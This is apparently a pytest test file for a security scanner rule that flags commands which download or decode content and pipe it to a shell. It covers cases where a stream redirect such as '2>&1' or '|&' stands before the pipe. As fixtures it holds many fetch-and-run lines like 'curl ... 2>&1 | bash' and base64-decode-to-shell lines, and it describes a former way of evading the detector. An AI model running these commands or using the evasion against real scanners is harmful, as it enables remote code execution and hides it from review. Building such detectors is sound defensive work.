"""A redirect of a stream before the pipe no longer hides SCAN-EXEC-001 (final review, RULES-3).

The gap between a downloader or a decoder and its pipe stopped at an ampersand (the text of the
design document is `[^\\n|;&]`), so one added token hid the critical rule: `base64 -d f 2>&1 | sh`
scanned `SAFE` with exit status 0 while `base64 -d f 2>/dev/null | sh` was `DO_NOT_INSTALL`. The
`&` of a redirect is no command separator, so it is let through, in the three patterns that wave B1
may edit: `EXEC_001[0]` and `EXEC_001[3]` (decision OD4, option b) and `EXEC_001_DECODE[0]`:

- the `&` after a `<` or a `>` is part of a redirect (`2>&1`, `>&2`, `<&0`, `>&-`, `>& file`);
- the `&` before a `>` is part of one too (`&>file`, `&>>file`);
- `|&` is a pipe (it hands on the error stream as well), also after a `tee` and with a redirect
  inside the arguments of a `tee`;
- the same two tokens are let through between the name of a decoder and its flag.

Any other `&` still ends the gap: a background job (`curl U & echo hi | sh`), `&&`, and the `&` of
`&&>`. The bound of the gap is still 200 characters, a redirect counting its characters like any
other. The CLEAN rows are what a looser gap would flag: a pipeline that holds no download or no
shell, and a line where a command separator stands between the download and the pipe.

Every line is joined from parts at run time, and each hit is read by the patterns, by the rule on
every surface and by a real scan of a script. The classes of characters are held the way
`char_set_helpers` holds them: a character that is added to a class and one that is dropped from it
both fail a row.
"""

import importlib
import re
from pathlib import Path
from typing import Final

import pytest

from tests.security.char_set_helpers import (
    BLANKS,
    HOLE,
    LINE_BREAK,
    Count,
    Slot,
    difference,
    repeats_read,
)
from tests.security.decode_cases import SURFACES, view_of
from tests.security.reverse_shell_helpers import scan_script
from tests.security.rule_helpers import make_ctx, places
from yakiire.security.models import Severity, Surface
from yakiire.security.rules import patterns
from yakiire.security.rules.code import exec_001

RULE: Final = "SCAN-EXEC-001"
CURL: Final = "cu" + "rl"
WGET: Final = "wg" + "et"
SH: Final = "s" + "h"
BASH: Final = "ba" + SH
B64: Final = "base" + "64"
XXD: Final = "xx" + "d"
OPENSSL: Final = "open" + "ssl"
URL: Final = "https://x.example/i." + SH
PIPE: Final = "|"
TEE: Final = "t" + "ee"
DOWNLOAD: Final = "EXEC_001"
DECODE: Final = "EXEC_001_DECODE"
GAP_LIMIT: Final = 200  # the characters between the downloader (or the flag) and the pipe
AMP_NAMES: Final = ("_AMP_AFTER", "_AMP_BEFORE")  # the two readings of the `&` of a redirect

type Row = tuple[str, str]  # a name for the report, a line

# the redirects of a stream that a command carries before its pipe: each one holds an ampersand
REDIRECTS: Final[tuple[Row, ...]] = (
    ("stderr-to-stdout", "2>&1"),
    ("stdout-to-stderr", ">&2"),
    ("one-to-two", "1>&2"),
    ("both-to-null", "&>/dev/null"),
    ("both-to-a-file-after-a-blank", "&> /tmp/l"),
    ("both-appended", "&>>/tmp/l"),
    ("null-then-stderr", ">/dev/null 2>&1"),
    ("stderr-then-null", "2>&1 >/dev/null"),
    ("close-stdout", ">&-"),
    ("close-stderr", "2>&-"),
    ("csh-style-both", ">& /tmp/l"),
    ("stdin-duplicated", "<&0"),
)
PIPES: Final[tuple[Row, ...]] = (("pipe", PIPE), ("pipe-with-stderr", PIPE + "&"))
DOWNLOADS: Final[tuple[Row, ...]] = (
    ("curl", f"{CURL} -fsSL {URL}"),
    ("wget", f"{WGET} -qO- {URL}"),
)
DECODERS: Final[tuple[Row, ...]] = (
    ("base64", f"{B64} -d f"),
    ("xxd", f"{XXD} -r -p f"),
    ("openssl", f"{OPENSSL} enc -d -aes-256-cbc -in f"),
)

# the lines of the review: each one scanned SAFE with exit status 0 before the fix
REVIEWED: Final[tuple[Row, ...]] = (
    ("curl-2>&1", f"{CURL} -fsSL {URL} 2>&1 {PIPE} {BASH}"),
    ("wget-2>&1", f"{WGET} -qO- {URL} 2>&1 {PIPE} {SH}"),
    ("base64-2>&1", f"{B64} -d f 2>&1 {PIPE} {SH}"),
    ("xxd-2>&1", f"{XXD} -r -p f 2>&1 {PIPE} {SH}"),
    ("base64-&>null", f"{B64} -d f &>/dev/null {PIPE} {SH}"),
    ("curl-null-then-2>&1", f"{CURL} {URL} >/dev/null 2>&1 {PIPE} {BASH}"),
    ("curl-&>file", f"{CURL} {URL} &> /tmp/l {PIPE} {BASH}"),
    ("curl-pipe-ampersand", f"{CURL} {URL} {PIPE}& {BASH}"),
    ("base64-pipe-ampersand", f"{B64} -d f {PIPE}& {SH}"),
)

# a download that the fourth pattern alone reads (a path, env or sudo with options, a tee), with
# the redirect before the first pipe, before the second or inside the arguments of the tee
LAUNCHED: Final[tuple[Row, ...]] = (
    ("path", f"{CURL} {URL} 2>&1 {PIPE} /bin/{SH}"),
    ("sudo-with-options", f"{CURL} {URL} 2>&1 {PIPE} sudo -E {BASH}"),
    ("env-with-an-assignment", f"{CURL} {URL} &>/dev/null {PIPE} env FOO=1 {SH}"),
    ("tee", f"{CURL} {URL} 2>&1 {PIPE} {TEE} /tmp/l {PIPE} {BASH}"),
    ("tee-then-stderr-pipe", f"{CURL} {URL} {PIPE} {TEE} /tmp/l {PIPE}& {BASH}"),
    ("tee-with-a-redirect", f"{CURL} {URL} {PIPE} {TEE} /tmp/l 2>&1 {PIPE} {BASH}"),
    ("tee-with-both-to-a-file", f"{CURL} {URL} {PIPE} {TEE} /tmp/l &>/dev/null {PIPE} {SH}"),
    ("two-tees", f"{CURL} {URL} 2>&1 {PIPE} {TEE} a 2>&1 {PIPE} {TEE} b {PIPE}& {SH}"),
    ("interpreter", f"{CURL} {URL} 2>&1 {PIPE} python3 -"),
)

# what the stage of a decoder reads that the first pattern of the download rule does not
DECODED_LAUNCHED: Final[tuple[Row, ...]] = (
    ("path", f"{B64} -d f 2>&1 {PIPE} /bin/{SH}"),
    ("sudo", f"{B64} -d f &>/dev/null {PIPE} sudo {BASH}"),
    ("tee", f"{B64} -d f 2>&1 {PIPE} {TEE} /tmp/l {PIPE} {SH}"),
    ("tee-with-a-redirect", f"{B64} -d f {PIPE} {TEE} /tmp/l 2>&1 {PIPE}& {SH}"),
    ("flag-after-a-redirect", f"{B64} f 2>&1 -d {PIPE} {SH}"),
    ("flag-after-both-to-null", f"{XXD} f &>/dev/null -r {PIPE} {SH}"),
    ("flag-after-a-stdin-redirect", f"{OPENSSL} enc <&0 -d {PIPE} {SH}"),
)

# harmless lines that a looser gap would read: no download or no shell, or a separator in between
CLEAN: Final[tuple[Row, ...]] = (
    ("a-pipeline-of-data", f"cat f 2>&1 {PIPE} python3 -m json.tool"),
    ("download-then-tee", f"{CURL} {URL} 2>&1 {PIPE} {TEE} log"),
    ("download-then-grep", f"{CURL} {URL} 2>&1 {PIPE} grep x"),
    ("download-then-jq", f"{CURL} {URL} 2>&1 {PIPE}& jq ."),
    ("download-then-the-pretty-printer", f"{CURL} -s {URL} 2>&1 {PIPE} python3 -m json.tool"),
    ("decode-then-tee", f"{B64} -d f 2>&1 {PIPE} {TEE} log"),
    ("decode-to-a-file", f"{B64} -d f 2>&1 > out.bin"),
    ("decode-then-jq", f"{B64} -d f 2>&1 {PIPE} jq ."),
    ("a-shell-with-no-download", f"echo hi 2>&1 {PIPE} {SH}"),
    ("download-background-job", f"{CURL} {URL} 2>&1 & echo hi {PIPE} {SH}"),
    ("download-and-list", f"{CURL} {URL} 2>&1 && echo hi {PIPE} {SH}"),
    ("download-semicolon", f"{CURL} {URL} 2>&1; echo hi {PIPE} {SH}"),
    ("download-or-list", f"{CURL} {URL} 2>&1 {PIPE}{PIPE} {SH}"),
    ("download-lone-ampersand", f"{CURL} {URL} & 2>&1 {PIPE} {SH}"),
    ("download-double-ampersand-and-a-redirect", f"{CURL} {URL} &&> f {PIPE} {SH}"),
    ("decode-background-job", f"{B64} -d f 2>&1 & echo hi {PIPE} {SH}"),
    ("decode-and-list", f"{B64} -d f 2>&1 && echo hi {PIPE} {SH}"),
    ("decode-semicolon", f"{B64} -d f 2>&1; echo hi {PIPE} {SH}"),
    ("decode-lone-ampersand", f"{B64} -d f & 2>&1 {PIPE} {SH}"),
    ("decode-double-ampersand-and-a-redirect", f"{B64} -d f &&> f {PIPE} {SH}"),
    ("decode-flag-after-a-background-job", f"{B64} f 2>&1 & ls -d {PIPE} {SH}"),
    ("decode-flag-after-an-and-list", f"{B64} f 2>&1 && ls -d {PIPE} {SH}"),
    ("tee-then-a-background-job", f"{CURL} {URL} {PIPE} {TEE} a 2>&1 & echo hi {PIPE} {SH}"),
    ("tee-then-a-lone-ampersand", f"{CURL} {URL} {PIPE} {TEE} a & {PIPE} {SH}"),
)

DOWNLOAD_HITS: Final[tuple[Row, ...]] = tuple(
    (f"{dname}-{rname}-{pname}", f"{download} {redirect} {pipe} {BASH}")
    for dname, download in DOWNLOADS
    for rname, redirect in REDIRECTS
    for pname, pipe in PIPES
)
DECODE_HITS: Final[tuple[Row, ...]] = tuple(
    (f"{dname}-{rname}-{pname}", f"{decoder} {redirect} {pipe} {SH}")
    for dname, decoder in DECODERS
    for rname, redirect in REDIRECTS
    for pname, pipe in PIPES
)
DOWNLOAD_LINES: Final = (*DOWNLOAD_HITS, *REVIEWED[:2], *REVIEWED[5:8], *LAUNCHED)
DECODE_LINES: Final = (*DECODE_HITS, *REVIEWED[2:5], REVIEWED[8], *DECODED_LAUNCHED)
ALL_HITS: Final = (*DOWNLOAD_LINES, *DECODE_LINES)


def _ids(rows: tuple[Row, ...]) -> list[str]:
    return [name for name, _ in rows]


def _download_readers(line: str) -> list[int]:
    return [i for i, each in enumerate(patterns.compiled(DOWNLOAD)) if each.search(line)]


def _decode_readers(line: str) -> list[int]:
    return [i for i, each in enumerate(patterns.compiled(DECODE)) if each.search(line)]


def _rule(line: str, surface: Surface = "code") -> list[tuple[str, int, int]]:
    return places(exec_001(view_of(line, surface), make_ctx()))


# --- the patterns ------------------------------------------------------------------------------


@pytest.mark.parametrize(("name", "line"), DOWNLOAD_HITS, ids=_ids(DOWNLOAD_HITS))
def test_a_download_with_a_redirect_before_the_pipe_is_read_by_both_download_patterns(
    name: str, line: str
) -> None:
    assert _download_readers(line) == [0, 3]
    assert _decode_readers(line) == []


@pytest.mark.parametrize(("name", "line"), DECODE_HITS, ids=_ids(DECODE_HITS))
def test_a_decoder_with_a_redirect_before_the_pipe_is_read_by_the_stage_pattern_only(
    name: str, line: str
) -> None:
    assert _decode_readers(line) == [0]
    assert _download_readers(line) == []


@pytest.mark.parametrize(("name", "line"), LAUNCHED, ids=_ids(LAUNCHED))
def test_a_download_that_is_launched_or_teed_is_read_by_the_fourth_pattern_alone(
    name: str, line: str
) -> None:
    assert _download_readers(line) == ([0, 3] if name == "interpreter" else [3])


@pytest.mark.parametrize(("name", "line"), DECODED_LAUNCHED, ids=_ids(DECODED_LAUNCHED))
def test_a_decoder_whose_program_is_launched_or_teed_is_read_with_the_redirect(
    name: str, line: str
) -> None:
    assert _decode_readers(line) == [0]


@pytest.mark.parametrize(("name", "line"), CLEAN, ids=_ids(CLEAN))
def test_a_line_that_holds_no_download_to_a_shell_is_read_by_no_pattern(
    name: str, line: str
) -> None:
    assert _download_readers(line) == []
    assert _decode_readers(line) == []


# --- the rule: one critical finding where the match starts, on every surface -------------------


@pytest.mark.parametrize("surface", SURFACES)
@pytest.mark.parametrize(("name", "line"), REVIEWED, ids=_ids(REVIEWED))
def test_a_reviewed_line_is_one_critical_finding_on_every_surface(
    name: str, line: str, surface: Surface
) -> None:
    (found,) = exec_001(view_of(line, surface), make_ctx())
    assert (found.rule_id, found.severity, found.confidence) == (RULE, Severity.CRITICAL, 0.9)
    assert (found.line, found.col, found.surface) == (1, 1, surface)


@pytest.mark.parametrize(("name", "line"), ALL_HITS, ids=_ids(ALL_HITS))
def test_each_hit_is_one_finding_of_the_rule_in_a_script(name: str, line: str) -> None:
    assert _rule(line) == [(RULE, 1, 1)]


@pytest.mark.parametrize("surface", SURFACES)
@pytest.mark.parametrize(("name", "line"), CLEAN, ids=_ids(CLEAN))
def test_no_surface_reads_a_clean_line_as_a_download_that_runs(
    name: str, line: str, surface: Surface
) -> None:
    assert _rule(line, surface) == []


SCANNED: Final = (*REVIEWED, *LAUNCHED[:2])


@pytest.mark.parametrize(("name", "line"), SCANNED, ids=_ids(SCANNED))
def test_a_script_with_a_redirect_before_the_pipe_is_do_not_install(
    tmp_path: Path, name: str, line: str
) -> None:
    exit_code, recommendation, rule_ids = scan_script(tmp_path, line)
    assert (exit_code, recommendation) == (1, "DO_NOT_INSTALL")
    assert RULE in rule_ids


@pytest.mark.parametrize(
    "name", ["download-then-tee", "decode-to-a-file", "download-background-job"]
)
def test_a_script_with_a_redirect_and_no_download_to_a_shell_is_not_flagged(
    tmp_path: Path, name: str
) -> None:
    line = dict(CLEAN)[name]
    exit_code, _, rule_ids = scan_script(tmp_path, line)
    assert RULE not in rule_ids
    assert exit_code == 0


def test_a_pipe_for_the_error_stream_at_the_start_of_a_line_joins_the_line_above_in_a_script() -> (
    None
):
    """`rules.logical` joins a line that starts with `|&` to the one above it as it does a `|`, and
    the joined line is then read: the download that was `SAFE` when it was split over two lines."""
    text = f"{CURL} {URL} 2>&1\n{PIPE}& {BASH}\n"
    assert places(exec_001(view_of(text, "code"), make_ctx())) == [(RULE, 1, 1)]


# --- the classes of characters and the bounds ---------------------------------------------------

# the three patterns that have a gap before a pipe, and the stage that each starts with
STAGES: Final[tuple[tuple[str, int, str], ...]] = (
    (DOWNLOAD, 0, f"{CURL} {URL}"),
    (DOWNLOAD, 3, f"{CURL} {URL}"),
    (DECODE, 0, f"{B64} -d f"),
)
STAGE_IDS: Final = [f"{name}[{index}]" for name, index, _ in STAGES]
# the stages with a `tee` before the pipe that a launcher or a tee may stand in front of
TEED_STAGES: Final = STAGES[1:]


def _gap_slots(stage: str) -> tuple[Slot, ...]:
    return (
        Slot(0, "before an ampersand", f"{stage} f{HOLE}&1 {PIPE} {SH}", "<>", is_gap=True),
        Slot(0, "after an ampersand", f"{stage} f &{HOLE}f {PIPE} {SH}", ">", is_gap=True),
        Slot(0, "after the pipe", f"{stage} f {PIPE}{HOLE} {SH}", "&" + BLANKS + LINE_BREAK),
    )


def _tee_slots(stage: str) -> tuple[Slot, ...]:
    return (
        Slot(
            0, "before an ampersand in a tee", f"{stage} {PIPE} {TEE} f{HOLE}&1 {PIPE} {SH}", "<>"
        ),
        Slot(0, "after an ampersand in a tee", f"{stage} {PIPE} {TEE} f &{HOLE}f {PIPE} {SH}", ">"),
        Slot(
            0,
            "after the pipe of a tee",
            f"{stage} {PIPE} {TEE} f {PIPE}{HOLE} {SH}",
            "&" + BLANKS + LINE_BREAK,
        ),
    )


def _flag_slots() -> tuple[Slot, ...]:
    """The gap between the name of a decoder and its flag lets the same two tokens through."""
    return (
        Slot(0, "flag after an ampersand", f"{B64} f{HOLE}&1 -d {PIPE} {SH}", "<>"),
        Slot(0, "flag after an ampersand, led", f"{B64} f &{HOLE}f -d {PIPE} {SH}", ">"),
    )


@pytest.mark.parametrize(("constant", "index", "stage"), STAGES, ids=STAGE_IDS)
def test_the_gap_lets_through_an_ampersand_only_where_a_redirect_has_one(
    constant: str, index: int, stage: str
) -> None:
    pattern = patterns.compiled(constant)[index]
    for slot in _gap_slots(stage):
        assert difference(pattern, slot) == ("", ""), slot.name


@pytest.mark.parametrize(("constant", "index", "stage"), TEED_STAGES, ids=STAGE_IDS[1:])
def test_the_arguments_of_a_tee_let_through_the_same_two_tokens(
    constant: str, index: int, stage: str
) -> None:
    pattern = patterns.compiled(constant)[index]
    for slot in _tee_slots(stage):
        assert difference(pattern, slot) == ("", ""), slot.name


def test_the_gap_between_the_name_of_a_decoder_and_its_flag_lets_the_same_two_tokens_through() -> (
    None
):
    pattern = patterns.compiled(DECODE)[0]
    for slot in _flag_slots():
        assert difference(pattern, slot) == ("", ""), slot.name


@pytest.mark.parametrize(("constant", "index", "stage"), STAGES, ids=STAGE_IDS)
def test_a_pipe_is_followed_by_at_most_one_ampersand(constant: str, index: int, stage: str) -> None:
    count = Count(index, "ampersands after the pipe", f"{stage} f {PIPE}{HOLE} {SH}", "&", (0, 1))
    assert repeats_read(patterns.compiled(constant)[index], count) == (0, 1)


@pytest.mark.parametrize(("constant", "index", "stage"), TEED_STAGES, ids=STAGE_IDS[1:])
def test_a_pipe_after_a_tee_is_followed_by_at_most_one_ampersand(
    constant: str, index: int, stage: str
) -> None:
    template = f"{stage} {PIPE} {TEE} f {PIPE}{HOLE} {SH}"
    count = Count(index, "ampersands after the pipe of a tee", template, "&", (0, 1))
    assert repeats_read(patterns.compiled(constant)[index], count) == (0, 1)


def _gap(before: str, redirect: str, length: int, *, redirect_first: bool) -> str:
    """`before`, a gap of exactly `length` characters that holds `redirect`, a pipe and a shell."""
    filler = "y" * (length - len(redirect) - 3)
    inner = f"{redirect} {filler}" if redirect_first else f"{filler} {redirect}"
    return f"{before} {inner} {PIPE} {SH}"


@pytest.mark.parametrize("redirect_first", [True, False], ids=["redirect-first", "redirect-last"])
@pytest.mark.parametrize("redirect", ["2>&1", "&>/dev/null", ">&2"])
@pytest.mark.parametrize(("constant", "index", "stage"), STAGES, ids=STAGE_IDS)
def test_the_gap_is_200_characters_and_a_redirect_counts_its_characters(
    constant: str, index: int, stage: str, redirect: str, redirect_first: bool
) -> None:
    before = CURL if constant == DOWNLOAD else f"{B64} -d"
    pattern = patterns.compiled(constant)[index]
    inside = _gap(before, redirect, GAP_LIMIT, redirect_first=redirect_first)
    outside = _gap(before, redirect, GAP_LIMIT + 1, redirect_first=redirect_first)
    assert len(inside.split(PIPE)[0]) - len(before) == GAP_LIMIT
    assert pattern.search(inside) is not None
    assert pattern.search(outside) is None


@pytest.mark.parametrize("name", ["download", "decode"])
def test_the_findings_of_a_redirect_line_start_at_the_downloader_or_the_decoder(name: str) -> None:
    line = (
        f"echo go; {CURL} {URL} 2>&1 {PIPE} {SH}"
        if name == "download"
        else (f"echo go; {B64} -d f 2>&1 {PIPE} {SH}")
    )
    assert _rule(line) == [(RULE, 1, line.index(CURL if name == "download" else B64) + 1)]


@pytest.mark.parametrize(("constant", "index", "stage"), STAGES, ids=STAGE_IDS)
def test_the_gap_never_holds_a_line_break(constant: str, index: int, stage: str) -> None:
    """A command is one line: a line break ends the gap, with a redirect in it or none."""
    pattern = patterns.compiled(constant)[index]
    template = f"{stage} a{HOLE}b 2>&1 {PIPE} {SH}"
    assert pattern.search(template.replace(HOLE, "x")) is not None
    assert pattern.search(template.replace(HOLE, LINE_BREAK)) is None


@pytest.mark.parametrize("module_name", ["patterns", "patterns_b1"])
def test_the_ampersand_of_a_redirect_has_one_reading_and_never_two(module_name: str) -> None:
    """`>&>` can be read as an `&` after a `>` and as an `&` before a `>`, and a lazy gap that
    tried both at every `&` cost 2 to the power of the number of them (19 of them: 23 seconds for
    16 KiB). The two readings are one set of cases, so that each `&` is read one way only; a `&` is
    a redirect's iff a `<` or a `>` stands before it or a `>` after it."""
    module = importlib.import_module(f"yakiire.security.rules.{module_name}")
    after, before = (re.compile(getattr(module, name)) for name in AMP_NAMES)
    for preceding in "<>x &|;":
        for following in ">x &|;":
            text = f"a{preceding}&{following}b"
            reads_after = after.match(text, 2) is not None
            reads_before = before.match(text, 2) is not None
            assert not (reads_after and reads_before), text
            assert (reads_after or reads_before) is (preceding in "<>" or following == ">"), text
